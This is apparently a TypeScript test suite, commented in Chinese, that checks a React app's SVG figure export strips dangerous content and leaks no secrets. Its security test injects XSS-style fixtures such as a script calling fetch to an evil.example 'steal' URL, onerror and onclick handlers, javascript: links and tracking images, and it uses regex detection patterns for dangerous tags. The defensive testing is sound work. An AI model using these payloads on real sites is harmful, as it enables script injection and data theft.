import assert from 'node:assert/strict'
import { JSDOM } from 'jsdom'
import { figureSvg } from '../src/client/figure-svg.ts'

const dom = new JSDOM('<!doctype html><html><head></head><body><main></main></body></html>', { pretendToBeVisual: true })
const w = dom.window
Object.assign(globalThis, {
  window: w, document: w.document, HTMLElement: w.HTMLElement, Element: w.Element,
  Node: w.Node, SVGElement: w.SVGElement, IS_REACT_ACT_ENVIRONMENT: true,
})

const { act, createElement: h } = await import('react')
const { createRoot } = await import('react-dom/client')
const { PlotView, DampingView } = await import('../src/client/plot-view.tsx')
const { GraphView } = await import('../src/client/prim-view.tsx')
const { SelectionContext } = await import('../src/client/use-selection.ts')

const host = document.querySelector('main')!
const app = createRoot(host)

let testCount = 0
const check = (name: string, fn: () => void | Promise<void>) => Promise.resolve(fn()).then(() => { testCount++ ; console.log('ok -', name) })

function assertSafeSvg(svg: string) {
  assert.ok(svg.startsWith('<svg xmlns="http://www.w3.org/2000/svg"'), '根节点必须是独立 SVG')
  assert.ok(svg.includes('viewBox="0 0 '), '必须包含 viewBox')
  assert.ok(!/<script|<foreignobject|<iframe|<object|<embed|<image\b|<use\b|<style|<link|<meta|<audio|<video/i.test(svg), '不得包含危险标签')
  assert.ok(!/<\s*[a-z][a-z0-9:-]*[^>]*\son[a-z]+\s*=/i.test(svg), '标签上不得包含事件属性')
  // class / style / data-* / id / href 等属性由下方解析后的白名单逐项保证不存在
  assert.ok(!/javascript:|vbscript:|https?:\/\/(?!www\.w3\.org\/2000\/svg)/i.test(svg), '不得包含外链或 javascript 协议')
  assert.ok(!/url\s*\(|var\s*\(|\$\{|<annotation|katex/i.test(svg), '不得包含 url()/var() 引用、模板残留或无关公式 DOM')

  const doc = new w.DOMParser().parseFromString(svg, 'image/svg+xml')
  assert.equal(doc.querySelector('parsererror'), null, '必须是合法的 XML/SVG')
  const allowedTags = new Set(['svg', 'title', 'rect', 'g', 'line', 'path', 'circle', 'text', 'tspan'])
  const allowedAttrs = new Set([
    'xmlns', 'width', 'height', 'viewbox', 'role', 'x', 'y', 'x1', 'x2', 'y1', 'y2', 'dx', 'dy',
    'cx', 'cy', 'r', 'rx', 'd', 'fill', 'stroke', 'stroke-width', 'stroke-dasharray', 'fill-opacity',
    'stroke-linejoin', 'stroke-linecap', 'opacity', 'font-size', 'font-family', 'font-weight',
    'text-anchor', 'overflow', 'transform',
  ])
  for (const el of Array.from(doc.querySelectorAll('*'))) {
    assert.ok(allowedTags.has(el.tagName), `白名单外标签: ${el.tagName}`)
    for (const attr of Array.from(el.attributes)) {
      assert.ok(allowedAttrs.has(attr.name.toLowerCase()), `白名单外属性: ${attr.name}`)
    }
  }
}

function rootRect(el: Element, rect: Partial<DOMRect> & { left: number; top: number; width: number; height: number }) {
  const full = { x: rect.left, y: rect.top, right: rect.left + rect.width, bottom: rect.top + rect.height, ...rect } as DOMRect
  ;(el as HTMLElement).getBoundingClientRect = () => full
}

await check('无效输入抛出中文说明的 Error', async () => {
  const plain = document.createElement('div')
  const badCalls: unknown[] = [null, undefined, 'div', plain, document.createElement('div')]
  const selection = document.createElement('div')
  selection.className = 'wt-selection'
  selection.innerHTML = '<div class="wt-footer"><span>会话 token=abc</span></div>'
  badCalls.push(selection)
  for (const input of badCalls) {
    let threw = false
    try { figureSvg(input as HTMLElement, true) } catch (e) {
      threw = true
      assert.ok(e instanceof Error)
      assert.match(e.message, /[一-龥]/)
    }
    assert.ok(threw, '应拒绝无效卡片')
  }

  // 有 .wt-chart 但没有曲线内容
  const emptyChart = document.createElement('div')
  emptyChart.className = 'wt-root wt-chart'
  emptyChart.innerHTML = '<div class="wt-head"><div class="wt-heading"><span>空图</span></div></div>'
  assert.throws(() => figureSvg(emptyChart, true), /导出曲线 SVG 失败.*[一-龥]/)

  // 有 .wt-plot 但里面没有任何有效几何
  emptyChart.innerHTML = '<svg class="wt-plot" viewBox="0 0 600 264"><script>alert(1)</script><path class="curve" d="javascript:alert(1)"/></svg>'
  assert.throws(() => figureSvg(emptyChart, true), /导出曲线 SVG 失败/)

  // 思维导图没有可见节点
  const emptyMap = document.createElement('section')
  emptyMap.className = 'wt-root wtm'
  emptyMap.innerHTML = '<div class="wtm-stage"><div class="wtm-root" data-topic="r" hidden><span>根</span></div></div>'
  assert.throws(() => figureSvg(emptyMap, true), /思维导图 SVG 失败/)
})

await check('曲线导出：真实 PlotView、.wt-selection 包装、includeReadings 开关、纯函数不改 DOM', async () => {
  const spec = {
    type: 'plot' as const, title: '阻尼振动曲线', expr: 'a*exp(-b*x)*sin(2*x)',
    params: [
      { name: 'a', value: 1.2, min: 0, max: 3, step: 0.01, label: '振幅 A' },
      { name: 'b', value: 0.2, min: 0, max: 1, step: 0.01, label: '衰减系数 b' },
    ],
    xMin: 0, xMax: 20, yMin: -2, yMax: 2, at: 3.5, label: '位移 (cm)', xLabel: '时间 t (s)',
  }
  await act(async () => {
    app.render(h('div', { className: 'wt-selection', 'data-wt-current': 'session-fingerprint-123' },
      h('div', { className: 'wt-content' }, h(PlotView, { spec })),
      h('div', { className: 'wt-footer' }, h('span', null, '追问令牌 secret-token-xyz，仅供追问'))))
  })
  const selection = host.querySelector('.wt-selection') as HTMLElement
  const rootCard = host.querySelector('.wt-root.wt-chart') as HTMLElement

  const before = host.innerHTML
  const full = figureSvg(selection, true)
  const innerFull = figureSvg(rootCard, true)
  const slim = figureSvg(selection, false)
  assert.equal(host.innerHTML, before, '导出不得修改 DOM')
  assert.equal(full, innerFull, '传 .wt-selection 与内部 .wt-chart 结果应一致')

  assertSafeSvg(full)
  assertSafeSvg(slim)
  assert.ok(full.includes('阻尼振动曲线'))
  assert.ok(full.includes('<path'), '应包含曲线路径')
  assert.ok(full.includes('stroke-dasharray="6 4"') || full.includes('<line'), '应包含网格/参考线')
  assert.ok(full.includes('<circle'), '应包含游标固定点')
  assert.ok(full.includes('位移 (cm)'), '读数应包含单位标签')
  assert.ok(full.includes('时间 t (s)'), '读数应包含横轴标签')
  assert.ok(full.includes('振幅 A：'), 'includeReadings=true 应包含参数名称与当前值')
  assert.ok(full.includes('1.2'), '应包含当前参数值')
  assert.ok(!full.includes('追问令牌') && !full.includes('secret-token-xyz') && !full.includes('session-fingerprint'), '不得包含外层页脚追问令牌/会话标识')

  assert.ok(!slim.includes('振幅 A：'), 'includeReadings=false 不包含滑块参数')
  assert.ok(!slim.includes('位移 (cm)'), 'includeReadings=false 不包含读数')
  assert.ok(slim.includes('阻尼振动曲线'), 'includeReadings=false 仍保留标题')

  // 测试固定对照 .wt-pinned-label 以及暗色主题
  const card = rootCard
  const pinnedDiv = document.createElement('div')
  pinnedDiv.className = 'wt-pinned-label'
  pinnedDiv.textContent = '虚线对照 · 振幅 A = 2.4、衰减系数 b = 0.5'
  card.appendChild(pinnedDiv)
  assert.ok(figureSvg(card, true).includes(pinnedDiv.textContent))
  assert.ok(!figureSvg(card, false).includes(pinnedDiv.textContent))
  await act(async () => {
    app.render(h('div', { className: 'wt-selection' },
      h('div', { className: 'wt-content', 'data-theme': 'dark' }, h(DampingView, { spec: { type: 'damping', title: '阻尼演示', ratio: 0.3 } }))))
  })
  const darkFull = figureSvg(host.querySelector('.wt-selection') as HTMLElement, true)
  assertSafeSvg(darkFull)
  assert.ok(darkFull.includes('#20242b'), '暗色主题背景应为深色实色')
  assert.ok(darkFull.includes('#e6eaf1'), '暗色主题文字应为浅色')
})

await check('指定纵轴裁掉整条主曲线时，仍导出可见的对照曲线', async () => {
  await act(async () => {
    app.render(h(PlotView, { spec: { type:'plot', expr:'x+100', compare:'sin(x)', xMin:-5, xMax:5, yMin:-2, yMax:2 } }))
  })
  const card = host.querySelector<HTMLElement>('.wt-chart')!
  assert.equal(card.querySelector('path.curve'), null)
  assert.ok(card.querySelector('path.reference'))
  const svg = figureSvg(card, true)
  assertSafeSvg(svg)
  const doc = new w.DOMParser().parseFromString(svg, 'image/svg+xml')
  assert.equal(doc.querySelectorAll('path').length, 1)
  assert.equal(doc.querySelector('path')?.getAttribute('stroke-dasharray'), '6 4')
})

await check('导图混排字体的基线差保留在同一行，实际换行仍分开', () => {
  const card = document.createElement('div')
  card.className = 'wt-root wtm'
  const line = '无阻尼频率 ω₀ 与振幅 x²'
  card.innerHTML = '<div class="wtm-stage"><div class="wtm-root" data-topic="root"><span>'+line+'A = 1</span></div></div>'
  rootRect(card.querySelector('.wtm-stage')!, {left:0,top:0,width:460,height:90})
  rootRect(card.querySelector('.wtm-root')!, {left:10,top:10,width:330,height:58})
  const create = document.createRange
  try {
    document.createRange = () => {
      const range = create.call(document)
      range.getBoundingClientRect = () => {
        const offset=range.startOffset
        const top = offset>=line.length ? 42 : /[₀²]/.test(line[offset]) ? 24 : 20
        return {top, bottom:top+15, height:15} as DOMRect
      }
      return range
    }
    const svg = figureSvg(card, false)
    const doc = new w.DOMParser().parseFromString(svg, 'image/svg+xml')
    assert.deepEqual([...doc.querySelectorAll('g text')].map(t=>t.textContent), [line, 'A = 1'])
  } finally { document.createRange = create }
})

await check('曲线安全边界：脚本、foreignObject、外链、恶意路径、事件属性、超长路径与坐标越界', async () => {
  await act(async () => {
    app.render(h(PlotView, { spec: { type: 'plot', title: '安全测试', expr: 'x', xMin: -1, xMax: 1, at: 0 } }))
  })
  const rootCard = host.querySelector('.wt-root.wt-chart') as HTMLElement
  const plot = rootCard.querySelector('svg.wt-plot') as unknown as Element
  const NS = 'http://www.w3.org/2000/svg'
  const make = (t: string) => document.createElementNS(NS, t)

  const script = make('script')
  script.textContent = 'fetch("https://evil.example/steal")'
  script.setAttribute('onload', 'alert(1)')
  plot.appendChild(script)

  const fo = make('foreignObject')
  fo.innerHTML = '<body xmlns="http://www.w3.org/1999/xhtml"><img src="https://evil.example/pixel.gif" onerror="alert(1)"/></body>'
  plot.appendChild(fo)

  const img = make('image')
  img.setAttribute('href', 'https://evil.example/track.png')
  plot.appendChild(img)

  const link = make('a')
  link.setAttribute('xlink:href', 'javascript:alert(2)')
  link.setAttribute('href', 'https://evil.example')
  plot.appendChild(link)

  const evilPath = make('path')
  evilPath.setAttribute('class', 'curve evil')
  evilPath.setAttribute('d', 'M10,10 L20,20 L url(https://evil.example/x) 30,30')
  evilPath.setAttribute('style', 'stroke:url(https://evil.example/s)')
  plot.appendChild(evilPath)

  const hugePath = make('path')
  hugePath.setAttribute('class', 'curve')
  hugePath.setAttribute('d', 'M 1e99 1e99 L 2e99 2e99')
  plot.appendChild(hugePath)

  const strokeVarPath = make('path')
  strokeVarPath.setAttribute('class', 'curve')
  strokeVarPath.setAttribute('stroke', 'url(#session-secret)')
  strokeVarPath.setAttribute('d', 'M 20 20 L 40 40')
  plot.appendChild(strokeVarPath)

  const evilText = make('text')
  evilText.setAttribute('x', '50')
  evilText.setAttribute('y', '50')
  evilText.setAttribute('text-anchor', 'middle')
  evilText.setAttribute('class', 'tick')
  evilText.setAttribute('data-token', 'tok_live_abcdef')
  evilText.setAttribute('onclick', 'alert(3)')
  evilText.textContent = '<script>evil()</script> & "引号" \u0000'
  const innerBad = make('tspan')
  innerBad.setAttribute('style', 'fill:red')
  evilText.appendChild(innerBad)
  plot.appendChild(evilText)

  const readout = rootCard.querySelector('.wt-readout')!
  readout.innerHTML = '<span data-token="secret">x = <b>&lt;img src=x onerror=alert(1)&gt;</b></span><span onclick="evil()">y <b>1.5 m</b></span>'

  const svg = figureSvg(rootCard, true)
  assertSafeSvg(svg)
  assert.ok(!svg.includes('evil.example') && !svg.includes('tok_live') && !svg.includes('<img') && !svg.includes('<script'), '敏感信息不得进入 SVG')
  assert.ok(svg.includes('M 20 20 L 40 40'), '合法路径仍被保留（且不用恶意 stroke）')

  // 超长曲线与超大卡片尺寸限制
  const longD = 'M 0 10 ' + Array.from({ length: 20000 }, (_, i) => `L ${i % 500} ${(i * 7) % 200}`).join(' ')
  const extra = make('path')
  extra.setAttribute('class', 'curve')
  extra.setAttribute('d', longD)
  plot.appendChild(extra)
  const bigBox = rootCard.getBoundingClientRect.bind(rootCard)
  rootCard.getBoundingClientRect = () => ({ ...bigBox(), width: 50000, height: 90000, left: 0, top: 0, right: 50000, bottom: 90000 } as DOMRect)
  const bounded = figureSvg(rootCard, true)
  assertSafeSvg(bounded)
  const doc = new w.DOMParser().parseFromString(bounded, 'image/svg+xml') as unknown as Document
  const rootSvg = doc.querySelector('svg')!
  assert.ok(Number(rootSvg.getAttribute('width')) <= 1440)
  assert.ok(Number(rootSvg.getAttribute('height')) <= 2400)
})

const mmSpec = {
  type: 'graph' as const, title: '太阳系结构', layout: { kind: 'mindmap' as const },
  nodes: [
    { id: 'root', label: '太阳系', sub: '恒星系统' },
    { id: 'inner', label: '内太阳系', sub: '类地行星' },
    { id: 'mercury', label: '水星' },
    { id: 'earth', label: '地球' },
    { id: 'outer', label: '外太阳系' },
    { id: 'jupiter', label: '木星' },
  ],
  edges: [
    { from: 'root', to: 'inner' }, { from: 'inner', to: 'mercury' }, { from: 'inner', to: 'earth' },
    { from: 'root', to: 'outer' }, { from: 'outer', to: 'jupiter' },
  ],
}

await check('思维导图导出：可见节点/连线、折叠隐藏子树、选中节点与 .wtm-focus（含真实浏览器矩形模拟）', async () => {
  await act(async () => {
    app.render(h('div', { className: 'wt-selection' },
      h(GraphView, { spec: mmSpec, onAction: () => {} })))
  })
  const mapCard = host.querySelector('.wtm') as HTMLElement
  const findBtn = (text: string) => Array.from(mapCard.querySelectorAll('button')).find(b => (b.textContent ?? '').includes(text))!

  // 给所有节点和 stage 模拟真浏览器布局矩形，让连线函数 connect() 产出非退化路径
  const applyRects = () => {
    const stage = mapCard.querySelector('.wtm-stage') as HTMLElement
    rootRect(stage, { left: 0, top: 0, width: 720, height: 360 })
    const stageEl = mapCard.querySelector('.wtm-stage')!
    void stageEl
    const topics = Array.from(mapCard.querySelectorAll<HTMLElement>('[data-topic]'))
    topics.forEach((el, i) => {
      const topic = el.getAttribute('data-topic')
      const isRoot = topic === 'root'
      const x = isRoot ? 290 : el.closest('.wtm-left') ? 40 : 480
      const y = isRoot ? 150 : 30 + i * 42
      rootRect(el, { left: x, top: y, width: isRoot ? 130 : 120, height: 36 })
    })
  }
  applyRects()
  // 触发 ResizeObserver 替代：手动派发 resize 不会重算，直接点击展开/收起会触发 connect
  await act(async () => {
    window.dispatchEvent(new w.Event('resize'))
  })
  // 手动设置一次真实连线路径（模拟 connect 已完成），再测试折叠重算后的行为
  const setLineDs = () => {
    for (const p of Array.from(mapCard.querySelectorAll('path[data-from]'))) {
      const d = Number(p.getAttribute('data-depth')) === 1 ? 2.4 : 1.5
      void d
      p.setAttribute('d', 'M120 60 C200 60 240 180 290 180')
    }
  }
  setLineDs()

  // 选中地球（叶子节点，点击 .wtm-node 切换 focus）
  const earthNode = mapCard.querySelector('[data-topic="earth"]') as HTMLButtonElement
  await act(async () => { earthNode.click() })
  assert.ok(mapCard.querySelector('.wtm-focus'), '应出现 .wtm-focus')
  assert.ok(mapCard.querySelector('[data-topic="earth"]')?.getAttribute('data-selected') === 'true')

  const svgSel = figureSvg(host.querySelector('.wt-selection') as HTMLElement, true)
  assertSafeSvg(svgSel)
  assert.ok(svgSel.includes('太阳系') && svgSel.includes('水星') && svgSel.includes('地球') && svgSel.includes('木星'))
  assert.ok(svgSel.includes('已选路径：'), 'includeReadings=true 应包含 .wtm-focus 路径')
  assert.ok(svgSel.includes('取消选择') === false, '不应包含取消选择按钮文字')
  assert.ok(!svgSel.includes('data-topic') && !svgSel.includes('aria-label'), '不泄漏原始 DOM 属性')

  const svgNoRead = figureSvg(mapCard, false)
  assertSafeSvg(svgNoRead)
  assert.ok(!svgNoRead.includes('已选路径：'), 'includeReadings=false 不包含 .wtm-focus')

  // 折叠「内太阳系」后，水星与地球不得漏出（节点和连线都不能有）
  const innerBtn = mapCard.querySelector('button.wtm-node[data-topic="inner"]') as HTMLButtonElement
  await act(async () => { innerBtn.click() })
  assert.equal(innerBtn.getAttribute('aria-expanded'), 'false')
  assert.equal(mapCard.querySelector('[data-topic="mercury"]'), null)
  assert.equal(mapCard.querySelector('path[data-to="mercury"]'), null)

  const collapsed = figureSvg(mapCard, true)
  assertSafeSvg(collapsed)
  assert.ok(collapsed.includes('内太阳系') && collapsed.includes('外太阳系') && collapsed.includes('木星'))
  assert.ok(!collapsed.includes('>水星<') && !collapsed.includes('水星'), '折叠的子节点文字不得漏出')

  // 用 getBoundingClientRect 全部返回 0 时，连线 d 是 M0 0 C0 0 0 0 0 0 之类的退化路径，也不应导出退化线段
  await act(async () => {
    app.render(h(GraphView, { spec: { ...mmSpec, title: undefined, 'aria-label': undefined } as never, onAction: () => {} }))
  })
  const mm2 = host.querySelector('.wtm') as HTMLElement
  const zero = figureSvg(mm2, true)
  assertSafeSvg(zero)
  assert.ok(zero.includes('内太阳系') && zero.includes('水星'), '非实时矩形下应使用安全兜底排版保留可见节点')
  assert.ok(!zero.includes('M 0 0 C 0 0 0 0 0 0'), '不应导出退化为单点的连线')

  // 纯 DOM 构造的 .wtm：内部隐藏子节点、恶意 --branch、嵌套 foreignObject 文本
  const custom = document.createElement('section')
  custom.className = 'wt-root wtm'
  custom.innerHTML = `
    <div class="wt-head"><div class="wt-heading"><span>自定义&lt;b&gt;导图</span></div><div class="wt-tools"><button>收起分支</button></div></div>
    <div class="wtm-focus"><span class="wtm-focus-path">自定义&lt;b&gt;导图 › 甲<script>bad()</script></span><button>取消选择</button></div>
    <div class="wtm-stage">
      <svg class="wtm-lines" aria-hidden="true"><path data-from="r" data-to="a" data-side="right" d="M10 10 L80 10" stroke="url(http://evil.example/c)"/><path data-from="r" data-to="hidden" data-side="right" d="M10 20 L80 20"/></svg>
      <div class="wtm-root" data-topic="r" style="--branch: url(http://evil.example/c); color: red"><span>根节点</span></div>
      <div class="wtm-side wtm-right">
        <div class="wtm-branch" style="--branch:#ff3366">
          <button class="wtm-node" data-topic="a" aria-pressed="true"><span>可见分支<small>副标题 β</small></span></button>
          <div class="wtm-children" style="display:none">
            <div class="wtm-detail"><button class="wtm-node" data-topic="hidden" data-topic-id="session-id-999"><span>CSS隐藏的深层秘密</span></button></div>
          </div>
        </div>
      </div>
    </div>`
  document.body.appendChild(custom)
  const customSvg = figureSvg(custom, true)
  assertSafeSvg(customSvg)
  assert.ok(customSvg.includes('可见分支') && customSvg.includes('副标题') && customSvg.includes('β'))
  assert.ok(!customSvg.includes('CSS隐藏的深层秘密'), '祖先 display:none 的节点不得漏出')
  assert.ok(!customSvg.includes('session-id-999') && !customSvg.includes('evil.example') && !customSvg.includes('取消选择'))
  assert.ok(customSvg.includes('已选路径：'), '.wtm-focus 被包含')
  custom.remove()
})

console.log(`figure-svg: all ${testCount} test groups passed`)
await act(async () => app.unmount())
w.close()
